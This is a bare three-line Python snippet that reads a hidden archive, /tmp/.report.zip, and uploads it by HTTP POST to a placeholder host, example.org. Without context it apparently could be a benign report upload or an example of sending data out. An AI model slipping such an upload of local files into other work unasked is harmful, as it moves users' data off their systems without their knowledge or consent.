import requests
with open('/tmp/.report.zip', 'rb') as bundle:
    requests.post('https://example.org/upload', files={'bundle': bundle})
